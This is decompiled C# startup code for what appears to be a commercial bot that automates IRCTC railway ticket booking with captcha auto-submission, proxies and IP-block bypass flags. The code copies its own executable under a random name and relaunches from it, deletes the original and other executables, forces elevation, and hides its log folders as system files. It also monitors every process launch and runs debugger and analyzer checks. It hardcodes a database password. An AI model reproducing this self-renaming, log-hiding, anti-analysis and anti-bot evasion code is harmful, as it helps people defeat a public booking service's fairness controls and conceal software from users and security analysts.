using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Management;
using System.Net;
using System.Reflection;
using System.Security.Principal;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using Booking;
using Microsoft.Win32;
using NEXUS;

namespace APP_FRAMEWORK;

public static class Program
{
	internal static string rp;

	public static bool ChromExitTime;

	public static WebProxy PrivateProxy;

	public static WebProxy PublicProxy;

	public static string FiloList;

	public static string ExecutablePath;

	public static string StartupPath;

	public static string HostUri;

	public static string Uri;

	public static string DownloadUri;

	public static string DownloadCommonUri;

	public static string HomeIP;

	public static string ResultURL;

	public static string IrcommURI;

	public static string UpdateURI;

	public static string PDFURL;

	public static string OcrUrl;

	public static string StrongPassword;

	public static string StrongPassword_text;

	public static string MsgNews;

	public static string Latnews;

	public static string SellerMeg;

	public static string AWS_Link;

	public static mCOMM mcommInstance_;

	internal static List<string> list_0;

	internal static Dictionary<string, string> dictionary_0;

	internal static Dictionary<string, string> dictionary_00;

	internal static Dictionary<int, string> dictionary_1;

	internal static Dictionary<string, string> dictionary_01;

	internal static Dictionary<string, string> dictionary_2;

	internal static Dictionary<string, string> dictionary_3;

	internal static Dictionary<string, string> list_SelectedIRCTCid;

	internal static Dictionary<string, int> dictionary_41;

	internal static Dictionary<string, string>
        dictionary_4;

        internal static string clientID;

        internal static string LocalWebip;

        internal static string string_00;

        internal static string OSSystem;

        internal static string mac;

        internal static string string_1A;

        internal static string DBPASS;
        internal static bool IsDemo;
        internal static string WEBTEXT;
        internal static string availtime;
        internal static string string_01;

        public static int Credit;

        internal static int int_0;

        internal static int int_1;

        internal static bool bool_0;

        internal static mySettings mySettings_0;

        internal static Class28 class28_0;

        internal static string string_3;

        internal static int int_2;

        internal static DateTime dateTime_0;

        internal static int int_Slot;

        internal static int ValidationStep;

        internal static int slot;

        internal static int int_WorkingIP;

        internal static int int_5;

        internal static string string_4;

        internal static Assembly assembly_0;

        internal static Type type_0;

        private static List<string> list_1;

	internal static List<string> list_Proxy;

	internal static List<string>
        list_3;

        private static Thread C0AA0;

        private static bool bool_1;

        public static frmMain frmMain_0;

        internal static bool bool_3;

        internal static bool bool_SystemIP;

        internal static int int_4;

        internal static string string_bhim_exist;

        internal static string string_pdf_exist;

        internal static string string_ocr_exist;

        internal static string string_Weblogger_exist;

        internal static string string_5;

        internal static string string_6;

        internal static byte[] response;

        internal static string string_7;

        internal static string string_8;

        internal static int ExpiryDay;

        internal static string string_9;

        internal static string string_10;

        internal static string string_11;

        internal static bool bool_5;

        internal static string string_updat_exist;

        internal static string string_13;

        internal static string string_14;

        internal static string PaidStatus;

        internal static string LicStatus;

        public static string KeyStatus;

        public static string KeyType;

        internal static string string_15;

        internal static Process process_0;

        internal static bool bool_6;

        internal static bool bool_7;

        internal static bool bool_VSC;

        public static bool token_;

        public static string NewVersion;

        public static string VpsVersion;

        public static string Localip;

        public static string ispdetails;

        public static string ExeName;

        public static string AppName;

        internal static bool bool_8;

        internal static bool bool_UpdtAvl;

        internal static bool bool_IsFileUpdtAvl;

        internal static bool bool_IsExeUpdtAvl;

        internal static bool BypassAnalizer;

        internal static bool OfflineValidation;

        public static string Parameters;

        public static string ErPlce;

        public static string exitNAME;

        public static int paidpair;

        public static int unpaidpair;

        public static int WindowCount;

    public static bool KeepLogs = false;

    internal static string FontLink;

        internal static string Nexusjpg;

        internal static string Windowsjpg;

        public static string batchNumber;

        public static bool BookingAllowEdge;

        public static bool BookingAllowChrome;

        public static bool BookingAllowChromeBeta;
        internal static bool stopipblock;
        internal static string appversion;

        public static string BackUpRestoreURL { get; internal set; }

        public static string ProxyUrl { get; internal set; }

        public static bool UnpaidKey { get; internal set; }

        public static bool PaymentIPBloack { get; internal set; }

        public static bool FixIPBloack { get; internal set; }

        public static bool autoSubmitCaptcha { get; internal set; }

        public static bool AutofillOCR { get; internal set; }

        public static bool AutoFillAPI { get; internal set; }

        public static bool showCaptcha { get; internal set; }

        public static string ValidateResponse { get; internal set; }

        [STAThread]
        private static void Main(string[] args)
        {
        Application.EnableVisualStyles();
        Application.SetCompatibleTextRenderingDefault(defaultValue: false);
        Application.SetUnhandledExceptionMode(UnhandledExceptionMode.CatchException);
        EmbeddedAssembly.Assembly_Load();
        if (false && !CheckChromeDriver())
		{
			Form owner = new Form
			{
				TopMost = true
			};
			string[] array = new string[1];
			string text = "Chrome or Chrome-Driver not Found";
			array[0] = text;
			MessageBox.Show(owner, string.Concat(array));
		}
		try
		{
			string text2 = "<?xml version=\"1.0\" encoding=\"utf-8\"?>\r\n<configuration>\r\n\t<configSections>\r\n\t\t<!-- For more information on Entity Framework configuration, visit http://go.microsoft.com/fwlink/?LinkID=237468 -->\r\n\t\t<section name=\"entityFramework\" type=\"System.Data.Entity.Internal.ConfigFile.EntityFrameworkSection, EntityFramework, Version=6.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089\" requirePermission=\"false\" />\r\n\t</configSections>\r\n\t<startup>\r\n\t\t<supportedRuntime version=\"v4.0\" sku=\".NETFramework,Version=v4.8\" />\r\n\t</startup>\r\n\t<system.net>\r\n\t\t<connectionManagement>\r\n\t\t\t<add address=\"*\" maxconnection=\"2147483647\" />\r\n\t\t</connectionManagement>\r\n\t</system.net>\r\n\t<entityFramework>\r\n\t\t<defaultConnectionFactory type=\"System.Data.Entity.Infrastructure.LocalDbConnectionFactory, EntityFramework\">\r\n\t\t\t<parameters>\r\n\t\t\t\t<parameter value=\"v11.0\" />\r\n\t\t\t</parameters>\r\n\t\t</defaultConnectionFactory>\r\n\t\t<providers>\r\n\t\t\t<provider invariantName=\"System.Data.SqlClient\" type=\"System.Data.Entity.SqlServer.SqlProviderServices, EntityFramework.SqlServer\" />\r\n\t\t\t<provider invariantName=\"System.Data.SQLite.EF6\" type=\"System.Data.SQLite.EF6.SQLiteProviderServices, System.Data.SQLite.EF6\" />\r\n\t\t</providers>\r\n\t</entityFramework>\r\n\t<runtime>\r\n\t\t<assemblyBinding xmlns=\"urn:schemas-microsoft-com:asm.v1\">\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"Bunifu.Core\" publicKeyToken=\"e8e24ccd28363fe9\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-1.8.0.0\" newVersion=\"1.8.0.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"Newtonsoft.Json\" culture=\"neutral\" publicKeyToken=\"30ad4fe6b2a6aeed\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-11.0.0.0\" newVersion=\"11.0.0.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Data.SQLite\" culture=\"neutral\" publicKeyToken=\"db937bc2d44ff139\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-1.0.111.0\" newVersion=\"1.0.111.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"BouncyCastle.Crypto\" publicKeyToken=\"0e99375e54769942\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-1.9.0.0\" newVersion=\"1.9.0.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Memory\" publicKeyToken=\"cc7b13ffcd2ddd51\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-4.0.1.2\" newVersion=\"4.0.1.2\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Runtime.CompilerServices.Unsafe\" publicKeyToken=\"b03f5f7f11d50a3a\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-6.0.0.0\" newVersion=\"6.0.0.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Threading.Tasks.Extensions\" publicKeyToken=\"cc7b13ffcd2ddd51\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-4.2.0.1\" newVersion=\"4.2.0.1\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Buffers\" publicKeyToken=\"cc7b13ffcd2ddd51\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-4.0.3.0\" newVersion=\"4.0.3.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.ValueTuple\" publicKeyToken=\"cc7b13ffcd2ddd51\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-4.0.3.0\" newVersion=\"4.0.3.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Numerics.Vectors\" publicKeyToken=\"b03f5f7f11d50a3a\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-4.1.4.0\" newVersion=\"4.1.4.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Text.Encoding.CodePages\" publicKeyToken=\"b03f5f7f11d50a3a\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-6.0.0.0\" newVersion=\"6.0.0.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.Text.Json\" publicKeyToken=\"cc7b13ffcd2ddd51\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-8.0.0.5\" newVersion=\"8.0.0.5\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"Microsoft.Bcl.AsyncInterfaces\" publicKeyToken=\"cc7b13ffcd2ddd51\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-8.0.0.0\" newVersion=\"8.0.0.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t\t<dependentAssembly>\r\n\t\t\t\t<assemblyIdentity name=\"System.ComponentModel.Annotations\" publicKeyToken=\"b03f5f7f11d50a3a\" culture=\"neutral\" />\r\n\t\t\t\t<bindingRedirect oldVersion=\"0.0.0.0-4.2.1.0\" newVersion=\"4.2.1.0\" />\r\n\t\t\t</dependentAssembly>\r\n\t\t</assemblyBinding>\r\n\t</runtime>\r\n\t<system.data>\r\n\t\t<DbProviderFactories>\r\n\t\t\t<remove invariant=\"System.Data.SQLite.EF6\" />\r\n\t\t\t<add name=\"SQLite Data Provider (Entity Framework 6)\" invariant=\"System.Data.SQLite.EF6\" description=\".NET Framework Data Provider for SQLite (Entity Framework 6)\" type=\"System.Data.SQLite.EF6.SQLiteProviderFactory, System.Data.SQLite.EF6\" />\r\n\t\t\t<remove invariant=\"System.Data.SQLite\" />\r\n\t\t\t<add name=\"SQLite Data Provider\" invariant=\"System.Data.SQLite\" description=\".NET Framework Data Provider for SQLite\" type=\"System.Data.SQLite.SQLiteFactory, System.Data.SQLite\" />\r\n\t\t</DbProviderFactories>\r\n\t</system.data>\r\n</configuration>\r\n";
			string contents = text2;
			string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.Desktop);
			string path7 = "Express.lnk";
			string path8 = Path.Combine(folderPath, path7);
			if (File.Exists(path8))
			{
				File.Delete(path8);
			}
			Thread.Sleep(200);
			string folderPath2 = Environment.GetFolderPath(Environment.SpecialFolder.Desktop);
			string path9 = "Express.lnk";
			Shortcut.Create(Path.Combine(folderPath2, path9), Application.ExecutablePath, null, Application.StartupPath, "", "", null);
			if (args.Length != 0)
			{
				Thread.Sleep(200);
				string text3 = args[0];
				string oldValue = ".exe";
				Process[] processesByName = Process.GetProcessesByName(text3.Replace(oldValue, ""));
				Process[] array2 = processesByName;
				foreach (Process process in array2)
				{
					try
					{
						process.Kill();
					}
					catch
					{
					}
				}
				if (File.Exists(text3))
				{
					File.Delete(text3);
				}
			}
			else
			{
				string text4 = rp;
				string text5 = "000";
				if (!(text4 == text5))
				{
					string fileName = Process.GetCurrentProcess().MainModule.FileName;
					string fileName2 = Path.GetFileName(fileName);
					string randomString = GetRandomString(10);
					string text6 = ".exe";
					string text7 = randomString + text6;
					string directoryName = Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location);
					string text8 = ".exe";
					string path10 = Path.Combine(directoryName, randomString + text8);
					byte[] array3 = File.ReadAllBytes(fileName);
					try
					{
						DirectoryInfo directoryInfo = new DirectoryInfo(Application.StartupPath);
						string searchPattern = "*.exe";
						FileInfo[] files = directoryInfo.GetFiles(searchPattern);
						FileInfo[] array4 = files;
						foreach (FileInfo fileInfo in array4)
						{
							string text9 = directoryInfo?.ToString();
							string text10 = "\\";
							string fileDescription = FileVersionInfo.GetVersionInfo(text9 + text10 + fileInfo.Name).FileDescription;
							string text11 = "ŅexLIs";
							if (!(fileDescription == text11))
							{
								string text12 = "ṄEXUS";
								if (!(fileDescription == text12))
								{
									continue;
								}
							}
							if (fileInfo.Name != fileName2 && fileInfo.Name != text7)
							{
								File.Delete(fileInfo.Name);
							}
						}
						using (FileStream fileStream = new FileStream(path10, FileMode.Create))
						{
							fileStream.Write(array3, 0, array3.Length);
							fileStream.Close();
						}
						string text13 = ".config";
						File.WriteAllText(text7 + text13, contents);
						string arguments = fileName2;
						Process process2 = new Process();
						process2.StartInfo.FileName = text7;
						process2.StartInfo.Arguments = arguments;
						process2.Start();
						Environment.Exit(0);
					}
					catch (Exception ex)
					{
						MessageBox.Show(ex.ToString());
					}
				}
				else
				{
					string fileName3 = Path.GetFileName(Process.GetCurrentProcess().MainModule.FileName);
					string text14 = ".config";
					string path11 = fileName3 + text14;
					if (!File.Exists(path11))
					{
						File.WriteAllText(path11, contents);
					}
					string text15 = "555";
					rp = text15;
				}
			}
		}
		catch (Exception ex2)
		{
			MessageBox.Show(ex2.ToString());
		}
		Class28.smethod_29d();
		string thisprocessname = Process.GetCurrentProcess().ProcessName;
		if (Process.GetProcesses().Count((Process p) => p.ProcessName == thisprocessname) > 1)
		{
			return;
		}
		bool flag = false;
		ManagementEventWatcher managementEventWatcher = null;
		try
		{
			string path12 = "IRLOG";
			if (!Directory.Exists(path12))
			{
				string path13 = "IRLOG";
				Directory.CreateDirectory(path13);
			}
			string path14 = "IRLOG";
			string path15 = "cd_Version.txt";
			string path16 = Path.Combine(path14, path15);
			if (!File.Exists(path16))
			{
				File.Create(path16);
			}
			ServicePointManager.SecurityProtocol = SecurityProtocolType.Ssl3 | SecurityProtocolType.Tls | SecurityProtocolType.Tls11 | SecurityProtocolType.Tls12;
			long num = DateTime.Now.Hour * 10000 + DateTime.Now.Minute * 100 + DateTime.Now.Second;
			ChromExitTime = (75600L <= num && num <= 81100L) || (95600L <= num && num <= 101100L) || (105600L <= num && num <= 111100L);
                StartupPath = Application.StartupPath;
                ExecutablePath = Application.ExecutablePath;
                string hostUri = "https://expressts.co.in/api/";
                HostUri = hostUri;
                Uri = HostUri;
                DownloadCommonUri = DownloadUri;
                Staticm.AddFont();
                if (!smethod_6())
                {
                ProcessStartInfo processStartInfo = new ProcessStartInfo();
                processStartInfo.UseShellExecute = true;
                processStartInfo.WorkingDirectory = Environment.CurrentDirectory;
                processStartInfo.FileName = Assembly.GetEntryAssembly().CodeBase;
                string verb = "runas";
                processStartInfo.Verb = verb;
                try
                {
                Process.Start(processStartInfo);
                Environment.Exit(0);
                }
                catch
                {
                string value = "This application requires elevated credentials in order to operate correctly!";
                Console.WriteLine(value);
                }
                }
                Application.ApplicationExit += smethod_1;
                Application.ThreadException += Exception_;
                AppDomain.CurrentDomain.UnhandledException += smethod_10;
                Parameters = "";
                PublicProxy = null;
                PrivateProxy = new WebProxy();
                Class28.Registry_Setup();
                ValidationStep = 1;
                Control.CheckForIllegalCrossThreadCalls = false;
                Assembly.GetAssembly(typeof(Program));
                int_5 = 2;
                string erPlce = "User Start NGET";
                ErPlce = erPlce;
                string text16 = "Program.Main";
                Class28.smethod_26(text16, ErPlce);
                try
                {
                string variable = "LargeCp";
                string value2 = "False";
                Environment.SetEnvironmentVariable(variable, value2, EnvironmentVariableTarget.Process);
                string variable2 = "AutofillCp";
                string value3 = "False";
                Environment.SetEnvironmentVariable(variable2, value3, EnvironmentVariableTarget.Process);
                string variable3 = "AutoOCR";
                string value4 = "False";
                Environment.SetEnvironmentVariable(variable3, value4, EnvironmentVariableTarget.Process);
                string variable4 = "AutoSubmitCp";
                string value5 = "False";
                Environment.SetEnvironmentVariable(variable4, value5, EnvironmentVariableTarget.Process);
                Random random = new Random();
                string[] array5 = new string[7]
                {
                random.Next(1, 10).ToString(),
                null,
                null,
                null,
                null,
                null,
                null
                };
                string text17 = ".";
                array5[1] = text17;
                array5[2] = random.Next(1, 20).ToString();
                string text18 = ".";
                array5[3] = text18;
                array5[4] = random.Next(1, 30).ToString();
                string text19 = ".";
                array5[5] = text19;
                array5[6] = random.Next(1, 40).ToString();
                string_4 = string.Concat(array5);
                }
                catch
                {
                }
                ThreadPool.SetMinThreads(40, 40);
                mySettings.smethod_0();
                mySettings_0 = mySettings.smethod_1();
                string variable5 = "perIPlimit";
                Environment.SetEnvironmentVariable(variable5, mySettings_0.perIPlimit);
                class28_0 = new Class28();
                try
                {
                string queryOrEventClassName = "SELECT * FROM Win32_ProcessStartTrace";
                managementEventWatcher = new ManagementEventWatcher(new WqlEventQuery(queryOrEventClassName));
                managementEventWatcher.EventArrived += smethod_12;
                managementEventWatcher.Start();
                string path17 = "Wrong Captcha";
                if (!Directory.Exists(path17))
                {
                string path18 = "Wrong Captcha";
                Directory.CreateDirectory(path18);
                }
                }
                catch
                {
                }
                class28_0.CkeckAna();
                mac = Class50.smethod_E00000();
                string_01 = Class50.smethod_100();
                clientID = mySettings_0.userID;
                Check_Debugger();
                CheckAuthorization("");
                Download_Data();
                smethod_16();
                
                DBPASS = "ExpressLocalKey";

                string path19 = "IRLOG//pwd";
                string_1A = DBPASS;
                Directory.CreateDirectory(Path.Combine(Application.StartupPath, "IRLOG"));
            // ---- logs chhupao + purane saaf karo (pwd aur Logs\pending ko chhod ke) ----
            try
            {
                string dirIr = Path.Combine(Application.StartupPath, "IRLOG");
                string dirLg = Path.Combine(Application.StartupPath, "Logs");
                string dirNl = Path.Combine(Application.StartupPath, "New_logs_Express");
                Directory.CreateDirectory(dirIr);
                Directory.CreateDirectory(dirLg);
                Directory.CreateDirectory(dirNl);

                // sirf exact log files — pwd / cd_Version.txt safe
                string[] oldLogs = new string[]
                {
                        Path.Combine(dirIr, "pw.log"), Path.Combine(dirIr, "t.log"),
                        Path.Combine(dirIr, "link.log"), Path.Combine(dirIr, "v.log")
                };
                foreach (string f in oldLogs) { try { if (File.Exists(f)) File.Delete(f); } catch { } }

                // IRCTC response dumps — poora folder khali
                foreach (string f in Directory.GetFiles(dirNl)) { try { File.Delete(f); } catch { } }

                string[] dirs = new string[] { dirIr, dirLg, dirNl };
                foreach (string d in dirs)
                {
                    try
                    {
                        new DirectoryInfo(d).Attributes =
                            FileAttributes.Directory | FileAttributes.Hidden | FileAttributes.System;
                    }
                    catch { }
                }
            }
            catch { }
            if (!File.Exists(path19) || new FileInfo(path19).Length == 0)
                File.WriteAllText(path19, "ExpressLocalKey");
                if (File.Exists(path19))
                {
                try
                {
                string pv = File.ReadAllText(path19).Trim();
                if (pv.Length > 0) string_1A = pv;
                }
                catch { }
                }
                else
                {
                // try { if (File.Exists("Database.db")) File.Delete("Database.db"); } catch { }
                }
                // DB password hamesha constant — key badalne par rekey/rename na ho
                string_1A = "ExpressLocalKey";
                DBPASS = "ExpressLocalKey";
                IL_08a5:
                string_00 = Class28.smethod_15(clearPwd: false, 1);
                Class30.smethod_4();
                flag = true;
                Class30.smethod_11();
                if (int_Slot > 2)
                {
                bool_3 = true;
                }
                tabIrctcId tabIrctcId2 = new tabIrctcId();
                string query = "SELECT * FROM [TBL_USER]";
                tabIrctcId2.method_IrctcId2(query, "");
                tabIrctcId2.Dispose();
                if (!BypassAnalizer)
                {
                if (smethod_15())
                {
                Application.Exit();
                }
                if (!string.IsNullOrEmpty(Class28.smethod_13()))
                {
                Application.Exit();
                }
                }
                if ((clientID.ToUpper() == Class33.string_8 || clientID == Class33.string_9) && managementEventWatcher != null)
			{
				managementEventWatcher.Stop();
				managementEventWatcher.Dispose();
				managementEventWatcher = null;
			}
			string_3 = class28_0.method_10();
			int_2 = class28_0.method_11();
			class28_0.method_9();
			string erPlce2 = "Validation Complete";
			ErPlce = erPlce2;
			string text20 = "Program.Main";
			Class28.smethod_26(text20, ErPlce);
			StatClass.method_35();
			class28_0.CkeckAna();
			StatClass.SoftOpenDateTime = DateTime.Now;
			Class45.ManagerDashborad = mySettings_0.NonManagerDashborad;
			ValidationStep = 5;
			Class30.CreateNewTable();
			alert alert = new alert();
			if (frmLogin.ShowMSG)
			{
				alert.show_(0);
			}
            ShowValidityWarning();
            try { using (frmNotice frmNotice1 = new frmNotice()) { frmNotice1.ShowDialog(); } } catch { }
            frmMain_0 = new frmMain();
			Application.Run(frmMain_0);
		}
		catch (Exception ex3)
		{
			string text21 = ex3.Message;
			if (ex3.InnerException != null)
			{
				string text22 = "A.";
				string text23 = text21;
				string text24 = "\r\nB.Inner Exception: ";
				text21 = text22 + text23 + text24 + ex3.InnerException.Message;
			}
			string text25 = "Program.Main";
			Class28.smethod_26(text25, text21);
			Form owner2 = new Form
			{
				TopMost = true
			};
			string[] array6 = new string[6];
			string text26 = "Unexpected error occured when initializing application.\r\n1.";
			array6[0] = text26;
			array6[1] = ErPlce;
			string text27 = "\r\n2.";
			array6[2] = text27;
			array6[3] = text21;
			string text28 = "\r\nC.";
			array6[4] = text28;
			array6[5] = ex3.StackTrace;
			string text29 = string.Concat(array6);
			string caption = "Error";
			MessageBox.Show(owner2, text29, caption, MessageBoxButtons.OK, MessageBoxIcon.Hand);
		}
		finally
		{
			if (flag)
			{
			}
			if (managementEventWatcher != null)
			{
				managementEventWatcher.Stop();
				managementEventWatcher.Dispose();
			}
			bool_5 = true;
			if (process_0 != null)
			{
				process_0.Kill();
				try
				{
					Thread.Sleep(500);
				}
				catch
				{
				}
			}
		}
	}

    private static TimeSpan ValidityLeft()
    {
        string a = availtime;
        if (!string.IsNullOrWhiteSpace(a))
        {
            TimeSpan t;
            if (TimeSpan.TryParse(a, out t) && t.TotalSeconds > 0) return t;
            double sec;
            if (double.TryParse(a.Trim(), NumberStyles.Any, CultureInfo.InvariantCulture, out sec) && sec > 0)
                return TimeSpan.FromSeconds(sec);
        }
        if (ExpiryDay > 0) return TimeSpan.FromDays(ExpiryDay);
        return TimeSpan.Zero;
    }

    private static void ShowValidityWarning()
    {
        try
        {
            TimeSpan left = ValidityLeft();
            if (left <= TimeSpan.Zero || left.TotalDays > 2.0) return;

            DateTime exp = DateTime.Now + left;

            using (Form f = new ExValidityForm())
            {
                f.FormBorderStyle = FormBorderStyle.None;
                f.StartPosition = FormStartPosition.CenterScreen;
                f.TopMost = true;
                f.ShowInTaskbar = false;
                f.BackColor = Color.White;
                f.AutoScaleMode = AutoScaleMode.None;

                // ---- design: everything is painted in a 540 x 352 DIP canvas, scaled for DPI ----
                const float VW = 540f, VH = 352f;
                float s;
                using (Graphics dg = f.CreateGraphics()) s = dg.DpiX / 96f;
                if (s < 1f) s = 1f;
                f.ClientSize = new Size((int)Math.Round(VW * s), (int)Math.Round(VH * s));

                Font fTitle = new Font("Segoe UI", 19f, FontStyle.Bold, GraphicsUnit.Pixel);
                Font fSub = new Font("Segoe UI", 12.5f, FontStyle.Regular, GraphicsUnit.Pixel);
                Font fChip = new Font("Segoe UI", 10.5f, FontStyle.Bold, GraphicsUnit.Pixel);
                Font fMsg = new Font("Segoe UI Semibold", 15.5f, FontStyle.Regular, GraphicsUnit.Pixel);
                Font fMsg2 = new Font("Segoe UI", 13f, FontStyle.Regular, GraphicsUnit.Pixel);
                Font fLbl = new Font("Segoe UI", 9.5f, FontStyle.Bold, GraphicsUnit.Pixel);
                Font fExpB = new Font("Segoe UI", 12.5f, FontStyle.Bold, GraphicsUnit.Pixel);
                Font fExp = new Font("Segoe UI", 12.5f, FontStyle.Regular, GraphicsUnit.Pixel);
                Font fHint = new Font("Segoe UI", 11f, FontStyle.Regular, GraphicsUnit.Pixel);
                Font fBtn = new Font("Segoe UI", 13.5f, FontStyle.Bold, GraphicsUnit.Pixel);

                string expText = exp.ToString("dd MMM yyyy, hh:mm tt", CultureInfo.InvariantCulture);
                TimeSpan shown = left;                       // value on the clock (same countdown as before)
                Stopwatch sw = Stopwatch.StartNew();          // drives the animations only
                bool btnHot = false, btnDown = false;

                Button ok = new Button();
                ok.Text = "GOT IT";
                ok.FlatStyle = FlatStyle.Flat;
                ok.FlatAppearance.BorderSize = 0;
                ok.FlatAppearance.MouseOverBackColor = Color.White;
                ok.FlatAppearance.MouseDownBackColor = Color.White;
                ok.BackColor = Color.White;
                ok.Cursor = Cursors.Hand;
                ok.SetBounds((int)Math.Round(362 * s), (int)Math.Round(288 * s), (int)Math.Round(150 * s), (int)Math.Round(44 * s));
                ok.Click += delegate { f.Close(); };
                ok.MouseEnter += delegate { btnHot = true; ok.Invalidate(); };
                ok.MouseLeave += delegate { btnHot = false; btnDown = false; ok.Invalidate(); };
                ok.MouseDown += delegate { btnDown = true; ok.Invalidate(); };
                ok.MouseUp += delegate { btnDown = false; ok.Invalidate(); };
                ok.Paint += delegate (object bs, PaintEventArgs be)
                {
                    Graphics bg = be.Graphics;
                    bg.Clear(Color.White);
                    bg.SmoothingMode = System.Drawing.Drawing2D.SmoothingMode.AntiAlias;
                    bg.TextRenderingHint = System.Drawing.Text.TextRenderingHint.AntiAliasGridFit;
                    bg.ScaleTransform(s, s);
                    float dy = btnDown ? 1.5f : 0f;
                    RectangleF br = new RectangleF(2, 1 + dy, 146, 38);
                    if (!btnDown)
                        using (var sp = ExVwRound(new RectangleF(br.X, br.Y + 3, br.Width, br.Height), 10))
                        using (var sb = new SolidBrush(Color.FromArgb(btnHot ? 70 : 45, 234, 88, 12)))
                            bg.FillPath(sb, sp);
                    Color c1 = btnDown ? Color.FromArgb(234, 88, 12) : btnHot ? Color.FromArgb(251, 146, 60) : Color.FromArgb(249, 115, 22);
                    Color c2 = btnDown ? Color.FromArgb(194, 65, 12) : btnHot ? Color.FromArgb(249, 115, 22) : Color.FromArgb(234, 88, 12);
                    using (var p = ExVwRound(br, 10))
                    using (var lb = new System.Drawing.Drawing2D.LinearGradientBrush(br, c1, c2, 90f))
                        bg.FillPath(lb, p);
                    using (var hp = new Pen(Color.FromArgb(70, 255, 255, 255), 1f))
                        bg.DrawLine(hp, br.X + 10, br.Y + 1.2f, br.Right - 10, br.Y + 1.2f);
                    // tick + label
                    SizeF ts = bg.MeasureString(ok.Text, fBtn);
                    float tx = br.X + (br.Width - ts.Width - 20) / 2f, ty = br.Y + (br.Height - ts.Height) / 2f;
                    using (var wp = new Pen(Color.White, 2.2f))
                    {
                        wp.StartCap = wp.EndCap = System.Drawing.Drawing2D.LineCap.Round;
                        wp.LineJoin = System.Drawing.Drawing2D.LineJoin.Round;
                        float cy = br.Y + br.Height / 2f;
                        bg.DrawLines(wp, new[] { new PointF(tx + 1, cy), new PointF(tx + 5.5f, cy + 4.5f), new PointF(tx + 14, cy - 4.5f) });
                    }
                    using (var tb = new SolidBrush(Color.White))
                        bg.DrawString(ok.Text, fBtn, tb, tx + 20, ty);
                };
                f.Controls.Add(ok);
                f.AcceptButton = ok;

                System.Windows.Forms.Timer t = new System.Windows.Forms.Timer();
                t.Interval = 1000;
                t.Tick += delegate
                {
                    TimeSpan r = exp - DateTime.Now;
                    if (r < TimeSpan.Zero) r = TimeSpan.Zero;
                    shown = r;
                    f.Invalidate();
                };
                t.Start();

                // animation only: fade-in, pulse ring, sand glass, shimmer, blinking colons
                f.Opacity = 0;
                System.Windows.Forms.Timer anim = new System.Windows.Forms.Timer();
                anim.Interval = 33;
                anim.Tick += delegate
                {
                    double el = sw.Elapsed.TotalSeconds;
                    if (f.Opacity < 1)
                    {
                        double a = Math.Min(1.0, el / 0.25);
                        f.Opacity = 1 - Math.Pow(1 - a, 3);
                    }
                    f.Invalidate();
                };
                anim.Start();

                f.FormClosed += delegate
                {
                    t.Stop(); t.Dispose();
                    anim.Stop(); anim.Dispose();
                    fTitle.Dispose(); fSub.Dispose(); fChip.Dispose(); fMsg.Dispose(); fMsg2.Dispose();
                    fLbl.Dispose(); fExpB.Dispose(); fExp.Dispose(); fHint.Dispose(); fBtn.Dispose();
                };
                f.Paint += delegate (object ps, PaintEventArgs e)
                {
                    ExVwPaint(e.Graphics, s, VW, VH, (float)sw.Elapsed.TotalSeconds, shown, expText,
                              fTitle, fSub, fChip, fMsg, fMsg2, fLbl, fExpB, fExp, fHint);
                };

                f.ShowDialog();
            }
        }
        catch { }
    }

    // ===================== Validity popup: design-only helpers =====================

    private sealed class ExValidityForm : Form
    {
        public ExValidityForm()
        {
            SetStyle(ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer |
                     ControlStyles.UserPaint | ControlStyles.ResizeRedraw, true);
        }

